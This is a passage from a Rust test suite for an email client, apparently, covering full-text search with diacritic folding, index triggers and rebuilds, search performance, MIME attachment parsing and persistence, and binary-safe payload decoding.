        let search_res = get_threads_from_db("TEST_ACCOUNT", "INBOX", raw);
        assert!(
            search_res.is_ok(),
            "get_threads_from_db returned Err for raw '{raw}': {:?}",
            search_res.err()
        );
    }

    // 4. Test massive query strings (10,000 characters)
    let long_query = "urgent ".repeat(1500);
    assert!(get_threads_from_db("TEST_ACCOUNT", "INBOX", &long_query).is_ok());

    let long_punct = "()\"\"**:: ".repeat(1000);
    assert!(get_threads_from_db("TEST_ACCOUNT", "INBOX", &long_punct).is_ok());
}

#[test]
fn test_challenger_multilingual_diacritic_folding() {
    use crate::db_core::open_db;
    use crate::db_queries::get_threads_from_db;
    use rusqlite::params;

    let conn = open_db().expect("open_db must succeed");
    let test_suffix = uuid::Uuid::new_v4().to_string();
    let acc_id = format!("acc_multi_{test_suffix}");

    // Email 1: French with varied accents and cedillas
    let id_fr = format!("fr_{test_suffix}");
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Noël Célèbre', 'noel@france.fr', 'dest@test.fr',
                 'Éléphant et crème brûlée dans la forêt', '2026-03-01 10:00:00',
                 'Où sont les garçons et les leçons d''août ? Ça commence bien avec ambiguë.')",
        params![id_fr, acc_id],
    ).unwrap();

    // Email 2: German umlauts and Eszett
    let id_de = format!("de_{test_suffix}");
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Jürgen Müller', 'juergen@deutschland.de', 'dest@test.fr',
                 'Schöne Grüße aus der Königsstraße', '2026-03-01 10:05:00',
                 'Wir essen Käse und Weißbrot über den Dächern von München.')",
        params![id_de, acc_id],
    ).unwrap();

    // Email 3: Spanish with tildes and inverted accents
    let id_es = format!("es_{test_suffix}");
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Señor Peña', 'pena@espana.es', 'dest@test.fr',
                 'Canción del año y pingüino', '2026-03-01 10:10:00',
                 'Mañana habrá información completa sobre la administración pública.')",
        params![id_es, acc_id],
    ).unwrap();

    // Email 4: Scandinavian (Danish / Norwegian / Swedish)
    let id_nordic = format!("nordic_{test_suffix}");
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Søren Åberg', 'soeren@danmark.dk', 'dest@test.fr',
                 'Smörgåsbord i København', '2026-03-01 10:15:00',
                 'Blåbær og rødgrød med fløde.')",
        params![id_nordic, acc_id],
    ).unwrap();

    // Email 5: Non-Latin scripts (Greek, Cyrillic, CJK, Emoji)
    let id_nonlatin = format!("nonlatin_{test_suffix}");
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Alexander', 'alex@world.org', 'dest@test.fr',
                 'Привет мир Ελληνικά 🚀 Projet Fusée', '2026-03-01 10:20:00',
                 'Москва, Αθήνα, 日本語のテスト, 中文搜索测试.')",
        params![id_nonlatin, acc_id],
    ).unwrap();

    // --- VERIFICATIONS ---

    // 1. French unaccented matches accented
    let res = get_threads_from_db(&acc_id, "INBOX", "elephant").unwrap();
    assert!(
        res.iter().any(|t| t.id == id_fr),
        "Unaccented 'elephant' must match 'Éléphant'"
    );

    let res = get_threads_from_db(&acc_id, "INBOX", "creme brulee").unwrap();
    assert!(
        res.iter().any(|t| t.id == id_fr),
        "'creme brulee' must match 'crème brûlée'"
    );

    let res = get_threads_from_db(&acc_id, "INBOX", "foret").unwrap();
    assert!(
        res.iter().any(|t| t.id == id_fr),
        "'foret' must match 'forêt'"
    );

    let res = get_threads_from_db(&acc_id, "INBOX", "noel").unwrap();
    assert!(
        res.iter().any(|t| t.id == id_fr),
        "'noel' must match 'Noël'"
    );

    let res = get_threads_from_db(&acc_id, "INBOX", "garcons").unwrap();
    assert!(
        res.iter().any(|t| t.id == id_fr),
        "'garcons' must match 'garçons'"
    );

    let res = get_threads_from_db(&acc_id, "INBOX", "ambigue").unwrap();
    assert!(
        res.iter().any(|t| t.id == id_fr),
        "'ambigue' must match 'ambiguë'"
    );

    // 2. German folding
    let res = get_threads_from_db(&acc_id, "INBOX", "schone").unwrap();
    assert!(
        res.iter().any(|t| t.id == id_de),
        "'schone' must match 'Schöne'"
    );

    let res = get_threads_from_db(&acc_id, "INBOX", "gruße").unwrap();
    assert!(
        res.iter().any(|t| t.id == id_de),
        "Umlaut folding 'gruße' must match 'Grüße'"
    );

    let res = get_threads_from_db(&acc_id, "INBOX", "munchen").unwrap();
    assert!(
        res.iter().any(|t| t.id == id_de),
        "'munchen' must match 'München'"
    );

    // 3. Spanish folding
    let res = get_threads_from_db(&acc_id, "INBOX", "cancion").unwrap();
    assert!(
        res.iter().any(|t| t.id == id_es),
        "'cancion' must match 'Canción'"
    );

    let res = get_threads_from_db(&acc_id, "INBOX", "ano").unwrap();
    assert!(res.iter().any(|t| t.id == id_es), "'ano' must match 'año'");

    let res = get_threads_from_db(&acc_id, "INBOX", "pinguino").unwrap();
    assert!(
        res.iter().any(|t| t.id == id_es),
        "'pinguino' must match 'pingüino'"
    );

    let res = get_threads_from_db(&acc_id, "INBOX", "manana").unwrap();
    assert!(
        res.iter().any(|t| t.id == id_es),
        "'manana' must match 'Mañana'"
    );

    // 4. Scandinavian folding
    let res = get_threads_from_db(&acc_id, "INBOX", "smorgasbord").unwrap();
    assert!(
        res.iter().any(|t| t.id == id_nordic),
        "'smorgasbord' must match 'Smörgåsbord'"
    );

    let res = get_threads_from_db(&acc_id, "INBOX", "københavn").unwrap();
    assert!(
        res.iter().any(|t| t.id == id_nordic),
        "'københavn' must match 'København'"
    );

    // 5. Non-Latin & Emoji queries: must not error and match appropriately
    let res = get_threads_from_db(&acc_id, "INBOX", "Привет").unwrap();
    assert!(
        res.iter().any(|t| t.id == id_nonlatin),
        "Cyrillic search must match"
    );

    let res = get_threads_from_db(&acc_id, "INBOX", "Ελληνικά").unwrap();
    assert!(
        res.iter().any(|t| t.id == id_nonlatin),
        "Greek search must match"
    );

    let res = get_threads_from_db(&acc_id, "INBOX", "🚀 Projet Fusée").unwrap();
    assert!(
        res.iter().any(|t| t.id == id_nonlatin),
        "Search with emoji must match textual words"
    );

    // Teardown
    conn.execute("DELETE FROM emails WHERE account_id = ?1", params![acc_id])
        .unwrap();
}

#[test]
fn test_challenger_trigger_lifecycle_and_edge_cases() {
    use crate::db_core::{open_db, rebuild_fts_index};
    use crate::db_queries::get_threads_from_db;
    use rusqlite::params;

    let mut conn = open_db().expect("open_db must succeed");
    let test_suffix = uuid::Uuid::new_v4().to_string();
    let acc_id = format!("acc_trig_edge_{test_suffix}");

    // --- 1. INSERT WITH ALL NULL OPTIONAL FIELDS ---
    let null_id = format!("null_msg_{test_suffix}");
    let unique_from = format!("only_{test_suffix}@domain.com");
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, cc_addresses, subject, date, body_plain, snippet)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, NULL, ?3, '', NULL, NULL, '2026-03-01 12:00:00', NULL, NULL)",
        params![null_id, acc_id, unique_from],
    ).expect("INSERT with NULL optional fields must succeed");

    let rowid: i64 = conn
        .query_row(
            "SELECT rowid FROM emails WHERE id = ?1",
            params![null_id],
            |r| r.get(0),
        )
        .unwrap();

    let fts_rowid: i64 = conn
        .query_row(
            "SELECT rowid FROM emails_fts WHERE rowid = ?1",
            params![rowid],
            |r| r.get(0),
        )
        .expect("Row with NULLs must be indexed in emails_fts");
    assert_eq!(rowid, fts_rowid);

    let res = get_threads_from_db(&acc_id, "INBOX", &unique_from).unwrap();
    assert_eq!(
        res.len(),
        1,
        "Must find email with NULL fields by its sender"
    );

    // --- 2. SNIPPET FALLBACK THEN BODY_PLAIN OVERWRITE ON UPDATE ---
    let snip_id = format!("snip_upd_{test_suffix}");
    let snip_term = format!("SnippetOnlyTerm_{test_suffix}");
    let body_term = format!("OverwrittenBodyTerm_{test_suffix}");

    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain, snippet)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Test', 'test@corp.fr', 'dest@corp.fr', 'Subj', '2026-03-01 12:00:00', NULL, ?3)",
        params![snip_id, acc_id, snip_term],
    ).unwrap();

    // Verify snippet matches before update
    let res = get_threads_from_db(&acc_id, "INBOX", &snip_term).unwrap();
    assert_eq!(res.len(), 1, "Snippet fallback must match");

    // Update with real body_plain
    conn.execute(
        "UPDATE emails SET body_plain = ?1 WHERE id = ?2",
        params![body_term, snip_id],
    )
    .unwrap();

    // Now body_term matches, snip_term NO LONGER matches
    let res_body = get_threads_from_db(&acc_id, "INBOX", &body_term).unwrap();
    assert_eq!(res_body.len(), 1, "Updated body must match");

    let res_snip = get_threads_from_db(&acc_id, "INBOX", &snip_term).unwrap();
    assert_eq!(
        res_snip.len(),
        0,
        "Old snippet must no longer match after body_plain is provided"
    );

    // --- 3. BATCH UPDATE AND BATCH DELETE ---
    let batch_folder = format!("BatchFolder_{test_suffix}");
    let initial_subj = format!("InitialBatchSubj_{test_suffix}");
    let updated_subj = format!("UpdatedBatchSubj_{test_suffix}");

    for i in 0..10 {
        let msg_id = format!("batch_{i}_{test_suffix}");
        conn.execute(
            "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
             VALUES (?1, ?2, ?3, ?1, ?1, 'Batch', 'batch@corp.fr', 'dest@corp.fr', ?4, '2026-03-01 12:00:00', 'Body')",
            params![msg_id, acc_id, batch_folder, initial_subj],
        ).unwrap();
    }

    // Verify all 10 match initial subject
    let res = get_threads_from_db(&acc_id, &batch_folder, &initial_subj).unwrap();
    assert_eq!(res.len(), 10, "All 10 emails must match initial subject");

    // Multi-row UPDATE
    conn.execute(
        "UPDATE emails SET subject = ?1 WHERE folder = ?2",
        params![updated_subj, batch_folder],
    )
    .unwrap();

    // All 10 must match updated subject, 0 match initial
    let res_old = get_threads_from_db(&acc_id, &batch_folder, &initial_subj).unwrap();
    assert_eq!(res_old.len(), 0, "0 emails should match old subject");

    let res_new = get_threads_from_db(&acc_id, &batch_folder, &updated_subj).unwrap();
    assert_eq!(
        res_new.len(),
        10,
        "All 10 emails must match updated subject"
    );

    // Multi-row DELETE
    conn.execute(
        "DELETE FROM emails WHERE folder = ?1",
        params![batch_folder],
    )
    .unwrap();
    let res_del = get_threads_from_db(&acc_id, &batch_folder, &updated_subj).unwrap();
    assert_eq!(
        res_del.len(),
        0,
        "All 10 emails must be deleted from search index"
    );

    // --- 4. TRANSACTION ROLLBACK ---
    let rb_id = format!("rollback_msg_{test_suffix}");
    let rb_term = format!("RollbackTerm_{test_suffix}");

    {
        let tx = conn.transaction().expect("Begin tx must succeed");
        tx.execute(
            "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
             VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Tx', 'tx@corp.fr', 'dest@corp.fr', ?3, '2026-03-01 12:00:00', 'Tx Body')",
            params![rb_id, acc_id, rb_term],
        ).unwrap();
        // Rollback
        tx.rollback().expect("Rollback must succeed");
    }

    // Rolled-back email must NOT exist in FTS5
    let res_rb = get_threads_from_db(&acc_id, "INBOX", &rb_term).unwrap();
    assert_eq!(
        res_rb.len(),
        0,
        "Rolled-back insertion must not persist in FTS5 index"
    );

    // --- 5. REBUILD_FTS_INDEX VERIFICATION ---
    let rebuild_term = format!("RebuildTerm_{test_suffix}");
    let reb_id = format!("reb_msg_{test_suffix}");
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Rebuild', 'reb@corp.fr', 'dest@corp.fr', ?3, '2026-03-01 12:00:00', 'Body')",
        params![reb_id, acc_id, rebuild_term],
    ).unwrap();

    // Intentionally delete row from FTS table to simulate unsynced/corrupted index
    let reb_rowid: i64 = conn
        .query_row(
            "SELECT rowid FROM emails WHERE id = ?1",
            params![reb_id],
            |r| r.get(0),
        )
        .unwrap();
    conn.execute(
        "DELETE FROM emails_fts WHERE rowid = ?1",
        params![reb_rowid],
    )
    .unwrap();
    let res_corrupt = get_threads_from_db(&acc_id, "INBOX", &rebuild_term).unwrap();
    assert_eq!(
        res_corrupt.len(),
        0,
        "Unindexed row returns 0 before rebuild"
    );

    // Rebuild index
    let count_rebuilt = rebuild_fts_index(&conn).expect("rebuild_fts_index must succeed");
    assert!(count_rebuilt >= 1, "Rebuild must index all existing emails");

    let res_restored = get_threads_from_db(&acc_id, "INBOX", &rebuild_term).unwrap();
    assert_eq!(
        res_restored.len(),
        1,
        "Rebuilt index must find the email again"
    );

    // --- 6. ROWID INVARIANT ---
    // Every email in emails table must have a row in emails_fts with matching rowid
    let orphaned_fts: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM emails_fts WHERE rowid NOT IN (SELECT rowid FROM emails)",
            [],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(orphaned_fts, 0, "There must be 0 orphan rows in emails_fts");

    let unindexed_emails: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM emails WHERE rowid NOT IN (SELECT rowid FROM emails_fts)",
            [],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(
        unindexed_emails, 0,
        "There must be 0 unindexed emails in emails table"
    );

    // Teardown
    conn.execute("DELETE FROM emails WHERE account_id = ?1", params![acc_id])
        .unwrap();
}

#[test]
fn test_challenger_stress_concurrency_and_performance() {
    use crate::db_core::open_db;
    use crate::db_queries::{count_threads_in_db, get_threads_page_from_db};
    use rusqlite::params;
    use std::time::Instant;

    let mut conn = open_db().expect("open_db must succeed");
    let test_suffix = uuid::Uuid::new_v4().to_string();
    let acc_id = format!("acc_perf2_{test_suffix}");

    let total_emails = 250;
    let target_term = format!("UrgentAudit2026_{test_suffix}");

    {
        let tx = conn.transaction().expect("Begin transaction failed");
        for i in 0..total_emails {
            let msg_id = format!("perf2_{i}_{test_suffix}");
            let (subj, body) = if i % 5 == 0 {
                (
                    format!("Rapport critique {} {}", i, target_term),
                    format!(
                        "Contenu détaillant les constats {} avec mention {}",
                        i, target_term
                    ),
                )
            } else {
                (
                    format!("Routine mensuelle {}", i),
                    format!(
                        "Corps standard du message numéro {} sans terme particulier.",
                        i
                    ),
                )
            };

            let folder = if i % 10 == 0 { "Corbeille" } else { "INBOX" };

            tx.execute(
                "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
                 VALUES (?1, ?2, ?3, ?1, ?1, 'Perf Test', 'perf@corp.fr', 'dest@corp.fr', ?4, '2026-03-01 12:00:00', ?5)",
                params![msg_id, acc_id, folder, subj, body],
            ).unwrap();
        }
        tx.commit().expect("Commit failed");
    }

    // 1. Measure latency of search over 250 emails
    let start = Instant::now();
    let (inbox_threads, next_page) =
        get_threads_page_from_db(&acc_id, "INBOX", &target_term, None).unwrap();
    let elapsed = start.elapsed();

    let expected_count = count_threads_in_db(&acc_id, "INBOX", &target_term).unwrap();
    assert!(expected_count > 0, "Must have matching threads in INBOX");

    assert!(
        elapsed.as_millis() < 200,
        "Search latency over 250 emails must be < 200ms, took {}ms",
        elapsed.as_millis()
    );

    // 2. Verify folder isolation: searching in INBOX does not return Corbeille emails
    for t in &inbox_threads {
        let folder: String = conn
            .query_row(
                "SELECT folder FROM emails WHERE id = ?1",
                params![t.id],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(
            folder, "INBOX",
            "INBOX search must return only INBOX emails"
        );
    }

    // 3. Verify pagination
    if expected_count > 50 {
        assert!(
            next_page.is_some(),
            "Must provide next_page_token when results exceed page size"
        );
    }

    // Teardown
    conn.execute("DELETE FROM emails WHERE account_id = ?1", params![acc_id])
        .unwrap();
}

#[test]
fn test_mime_parsing_and_rfc3501_part_ids() {
    use crate::net_mail::extract_attachments_from_message;

    // 1. Structure complexe multipart/mixed contenant un multipart/alternative et 2 pièces jointes
    let raw_email = concat!(
        "From: expediteur@entreprise.fr\r\n",
        "To: destinataire@entreprise.fr\r\n",
        "Subject: Rapport financier Q4\r\n",
        "MIME-Version: 1.0\r\n",
        "Content-Type: multipart/mixed; boundary=\"MIXED_BOUND\"\r\n",
        "\r\n",
        "--MIXED_BOUND\r\n",
        "Content-Type: multipart/alternative; boundary=\"ALT_BOUND\"\r\n",
        "\r\n",
        "--ALT_BOUND\r\n",
        "Content-Type: text/plain; charset=utf-8\r\n",
        "Content-Transfer-Encoding: 7bit\r\n",
        "\r\n",
        "Bonjour, veuillez trouver ci-joint le rapport.\r\n",
        "--ALT_BOUND\r\n",
        "Content-Type: text/html; charset=utf-8\r\n",
        "Content-Transfer-Encoding: 7bit\r\n",
        "\r\n",
        "<p>Bonjour, veuillez trouver ci-joint le <b>rapport</b>.</p>\r\n",
        "--ALT_BOUND--\r\n",
        "--MIXED_BOUND\r\n",
        "Content-Type: application/pdf; name=\"rapport_q4.pdf\"\r\n",
        "Content-Disposition: attachment; filename=\"rapport_q4.pdf\"\r\n",
        "Content-Transfer-Encoding: base64\r\n",
        "\r\n",
        "JVBERi0xLjQKJeLjz9MKMSAwIG9iajw8L1R5cGUvQ2F0YWxvZz4+ZW5kb2JqCg==\r\n",
        "--MIXED_BOUND\r\n",
        "Content-Type: image/png\r\n",
        "Content-Disposition: attachment; filename=\"=?UTF-8?Q?Sch=C3=A9ma_Synth=C3=A8se.png?=\"\r\n",
        "Content-Transfer-Encoding: base64\r\n",
        "\r\n",
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==\r\n",
        "--MIXED_BOUND--\r\n"
    );

    let parsed = mail_parser::MessageParser::default()
        .parse(raw_email.as_bytes())
        .expect("Le message multipart doit être analysé sans erreur");

    let attachments = extract_attachments_from_message(&parsed);

    assert_eq!(
        attachments.len(),
        2,
        "Deux pièces jointes doivent être extraites"
    );

    // Première pièce jointe : rapport_q4.pdf
    let att1 = &attachments[0];
    assert_eq!(
        att1.part_id, "2",
        "Le part-id RFC 3501 doit être '2' (après le multipart/alternative '1')"
    );
    assert_eq!(att1.filename, "rapport_q4.pdf");
    assert_eq!(att1.mime_type, "application/pdf");
    assert_eq!(att1.transfer_encoding, "base64");
    assert!(
        !att1.is_inline,
        "Un Content-Disposition attachment n'est pas inline"
    );

    // Deuxième pièce jointe : Schéma_Synthèse.png avec nom RFC 2047
    let att2 = &attachments[1];
    assert_eq!(att2.part_id, "3", "Le part-id RFC 3501 doit être '3'");
    assert_eq!(
        att2.filename, "Schéma Synthèse.png",
        "Le nom RFC 2047 doit être décodé en UTF-8 propre"
    );
    assert_eq!(att2.mime_type, "image/png");
    assert_eq!(att2.transfer_encoding, "base64");
    assert!(!att2.is_inline);

    // 2. Message simple sans pièce jointe
    let plain_email = concat!(
        "From: simple@example.org\r\n",
        "To: dest@example.org\r\n",
        "Subject: Simple\r\n",
        "Content-Type: text/plain; charset=utf-8\r\n",
        "\r\n",
        "Juste du texte.\r\n"
    );
    let parsed_plain = mail_parser::MessageParser::default()
        .parse(plain_email.as_bytes())
        .unwrap();
    let plain_attachments = extract_attachments_from_message(&parsed_plain);
    assert!(
        plain_attachments.is_empty(),
        "Un message purement texte ne doit comporter aucune pièce jointe"
    );

    // 3. Message avec image purement inline munie de Content-ID
    let inline_email = concat!(
        "From: inline@example.org\r\n",
        "To: dest@example.org\r\n",
        "Subject: Inline test\r\n",
        "Content-Type: multipart/related; boundary=\"REL_BOUND\"\r\n",
        "\r\n",
        "--REL_BOUND\r\n",
        "Content-Type: text/html\r\n",
        "\r\n",
        "<img src=\"cid:logo123@corp.fr\"/>\r\n",
        "--REL_BOUND\r\n",
        "Content-Type: image/png\r\n",
        "Content-ID: <logo123@corp.fr>\r\n",
        "Content-Disposition: inline; filename=\"logo.png\"\r\n",
        "Content-Transfer-Encoding: base64\r\n",
        "\r\n",
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==\r\n",
        "--REL_BOUND--\r\n"
    );
    let parsed_inline = mail_parser::MessageParser::default()
        .parse(inline_email.as_bytes())
        .unwrap();
    let inline_atts = extract_attachments_from_message(&parsed_inline);
    assert_eq!(inline_atts.len(), 1);
    assert_eq!(inline_atts[0].part_id, "2");
    assert!(
        inline_atts[0].is_inline,
        "L'image liée par CID doit être marquée is_inline = true"
    );
    assert_eq!(
        inline_atts[0].content_id.as_deref(),
        Some("logo123@corp.fr")
    );
}

#[test]
fn test_attachments_database_persistence_and_batch_reading() {
    use crate::db_core::{delete_account_from_db, open_db, save_account_to_db, AccountRecord};
    use crate::db_queries::get_threads_page_from_db;
    use rusqlite::params;

    let test_suffix = uuid::Uuid::new_v4().to_string();
    let acc_id = format!("acc_test_att_{test_suffix}");

    save_account_to_db(&AccountRecord {
        id: acc_id.clone(),
        name: "Test Attachments".to_string(),
        email: format!("user_{test_suffix}@domain.fr"),
        provider: "generic".to_string(),
        imap_host: "127.0.0.1".to_string(),
        imap_port: 993,
        smtp_host: "127.0.0.1".to_string(),
        smtp_port: 587,
        auth_type: "password".to_string(),
        signature: "".to_string(),
    })
    .unwrap();

    let conn = open_db().unwrap();

    let msg1_id = format!("{acc_id}:INBOX:msg-101");
    let msg2_id = format!("{acc_id}:INBOX:msg-102");
    let msg3_id = format!("{acc_id}:INBOX:msg-103");

    // 1. Insertion de 3 courriels (msg1 et msg2 avec pièces jointes, msg3 sans)
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain, has_attachments)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Expediteur', 'exp@dom.fr', 'dest@dom.fr', 'Sujet 1', '2026-11-05 10:01:00', 'Corps 1', 1)",
        params![msg1_id, acc_id],
    ).unwrap();

    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain, has_attachments)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Expediteur', 'exp@dom.fr', 'dest@dom.fr', 'Sujet 2', '2026-11-05 10:02:00', 'Corps 2', 1)",
        params![msg2_id, acc_id],
    ).unwrap();

    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain, has_attachments)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Expediteur', 'exp@dom.fr', 'dest@dom.fr', 'Sujet 3', '2026-11-05 10:03:00', 'Corps 3', 0)",
        params![msg3_id, acc_id],
    ).unwrap();

    // 2. Insertion des pièces jointes dans email_attachments
    // msg1 possède 2 pièces jointes régulières et 1 inline (qui doit être ignorée en liste)
    conn.execute(
        "INSERT INTO email_attachments (id, email_id, account_id, part_id, filename, mime_type, size, is_inline)
         VALUES (?1, ?2, ?3, '2', 'contrat.pdf', 'application/pdf', 54321, 0)",
        params![format!("{msg1_id}:2"), msg1_id, acc_id],
    ).unwrap();

    conn.execute(
        "INSERT INTO email_attachments (id, email_id, account_id, part_id, filename, mime_type, size, is_inline)
         VALUES (?1, ?2, ?3, '3', 'devis.xlsx', 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet', 25600, 0)",
        params![format!("{msg1_id}:3"), msg1_id, acc_id],
    ).unwrap();

    conn.execute(
        "INSERT INTO email_attachments (id, email_id, account_id, part_id, filename, mime_type, size, is_inline)
         VALUES (?1, ?2, ?3, '1.2', 'signature_logo.png', 'image/png', 1024, 1)",
        params![format!("{msg1_id}:1.2"), msg1_id, acc_id],
    ).unwrap();

    // msg2 possède 1 pièce jointe
    conn.execute(
        "INSERT INTO email_attachments (id, email_id, account_id, part_id, filename, mime_type, size, is_inline)
         VALUES (?1, ?2, ?3, '2', 'photo.jpg', 'image/jpeg', 1048576, 0)",
        params![format!("{msg2_id}:2"), msg2_id, acc_id],
    ).unwrap();

    // 3. Appel de get_threads_page_from_db pour charger la page
    let (threads, _) = get_threads_page_from_db(&acc_id, "INBOX", "", None)
        .expect("Chargement des threads avec pièces jointes");

    assert_eq!(threads.len(), 3, "Les 3 threads doivent être renvoyés");

    let t1 = threads
        .iter()
        .find(|t| t.id == msg1_id)
        .expect("Thread 1 présent");
    let t1_msg = t1.conversation.first().expect("Message 1 présent");
    assert_eq!(
        t1_msg.attachments.len(),
        2,
        "Thread 1 doit comporter exactement 2 pièces jointes non-inline"
    );
    assert_eq!(t1_msg.attachments[0].filename, "contrat.pdf");
    assert_eq!(t1_msg.attachments[0].size, 54321);
    assert_eq!(t1_msg.attachments[0].mime_type, "application/pdf");
    assert_eq!(t1_msg.attachments[1].filename, "devis.xlsx");
    assert_eq!(t1_msg.attachments[1].size, 25600);

    let t2 = threads
        .iter()
        .find(|t| t.id == msg2_id)
        .expect("Thread 2 présent");
    let t2_msg = t2.conversation.first().expect("Message 2 présent");
    assert_eq!(
        t2_msg.attachments.len(),
        1,
        "Thread 2 doit comporter 1 pièce jointe"
    );
    assert_eq!(t2_msg.attachments[0].filename, "photo.jpg");
    assert_eq!(t2_msg.attachments[0].size, 1048576);

    let t3 = threads
        .iter()
        .find(|t| t.id == msg3_id)
        .expect("Thread 3 présent");
    let t3_msg = t3.conversation.first().expect("Message 3 présent");
    assert!(
        t3_msg.attachments.is_empty(),
        "Thread 3 sans pièce jointe doit avoir une liste vide"
    );

    // 4. Vérification de la suppression en cascade lors de la suppression de courriel
    conn.execute("DELETE FROM emails WHERE id = ?1", params![msg1_id])
        .unwrap();
    let count: i64 = conn
        .query_row(
            "SELECT count(*) FROM email_attachments WHERE email_id = ?1",
            params![msg1_id],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(
        count, 0,
        "Les pièces jointes du message supprimé doivent être purgées automatiquement"
    );

    // Nettoyage du compte
    delete_account_from_db(&acc_id).unwrap();
}

#[test]
fn test_binary_safety_attachment_payload_decoding() {
    use crate::net_mail::decode_transfer_encoded_payload;
    use base64::Engine as _;

    // 1. Vecteur binaire arbitraire complexe : octets nuls, tous les codes 0..=255, magic numbers PDF et PNG
    let mut original_binary: Vec<u8> = Vec::new();
    original_binary.extend_from_slice(b"%PDF-1.7\r\n\x00\x01\x02\xFF\xFE\xFD");
    for b in 0u8..=255u8 {
        original_binary.push(b);
    }
    original_binary.extend_from_slice(b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR");
    for _ in 0..10 {
        original_binary.extend_from_slice(&[0x00, 0xFF, 0x7F, 0x80, 0xAA, 0x55]);
    }

    // 2. Test Base64 avec pliage RFC 2045 (CRLF toutes les 76 colonnes) et espaces
    let standard_b64 = base64::engine::general_purpose::STANDARD.encode(&original_binary);
    let mut folded_b64 = String::new();
    for chunk in standard_b64.as_bytes().chunks(76) {
        folded_b64.push_str(std::str::from_utf8(chunk).unwrap());
        folded_b64.push_str("\r\n");
    }
    folded_b64.push_str("   \r\n"); // Espaces et retours charriot résiduels de flux IMAP

    let decoded_b64 = decode_transfer_encoded_payload(folded_b64.as_bytes(), "base64")
        .expect("Le décodage Base64 doit réussir");

    assert_eq!(
        decoded_b64.len(),
        original_binary.len(),
        "La taille des octets décodés doit être strictement identique"
    );
    assert_eq!(
        decoded_b64,
        original_binary,
        "Les octets décodés depuis le Base64 doivent correspondre à l'identique (zéro corruption binaire)"
    );

    // 3. Test Quoted-Printable avec sauts de ligne doux (=) et octets échappés
    let qp_payload = concat!(
        "Donn=C3=A9es binaires avec octet nul=00 et octet max=FF=\r\n",
        "Deuxi=C3=A8me ligne avec retour chariot=0D=0A et symbole =3D=\r\n",
        "Fin du bloc=21"
    );
    let decoded_qp = decode_transfer_encoded_payload(qp_payload.as_bytes(), "quoted-printable")
        .expect("Le décodage Quoted-Printable doit réussir");

    assert!(
        decoded_qp.contains(&0x00),
        "L'octet nul 0x00 doit être préservé sans tronquer la chaîne"
    );
    assert!(
        decoded_qp.contains(&0xFF),
        "L'octet 0xFF doit être fidèlement décodé"
    );
    assert!(
        decoded_qp.contains(&b'='),
        "Le symbole = échappé par =3D doit être préservé"
    );

    // 4. Vérification de la compatibilité IPC Base64 : pas de \r ni de \n
    let ipc_base64 = base64::engine::general_purpose::STANDARD.encode(&decoded_b64);
    assert!(
        !ipc_base64.contains('\r'),
        "La sortie Base64 pour IPC ne doit pas contenir de \\r"
    );
    assert!(
        !ipc_base64.contains('\n'),
        "La sortie Base64 pour IPC ne doit pas contenir de \\n"
    );

    let roundtrip_bytes = base64::engine::general_purpose::STANDARD
        .decode(&ipc_base64)
        .expect("Le réencodage IPC doit être décodable par atob() côté JavaScript");
    assert_eq!(
        roundtrip_bytes, original_binary,
        "Le cycle complet IPC doit préserver 100% des octets"
    );
}

#[test]
fn test_m2_challenger_cascade_delete_and_triggers() {
    use crate::db_core::{delete_account_from_db, open_db, save_account_to_db, AccountRecord};
    use rusqlite::params;

    let conn = open_db().expect("open_db must succeed");
    let test_suffix = uuid::Uuid::new_v4().to_string();
    let acc_id = format!("acc_m2_chal_cascade_{test_suffix}");

    save_account_to_db(&AccountRecord {
        id: acc_id.clone(),
        name: "Challenger Cascade Test".to_string(),
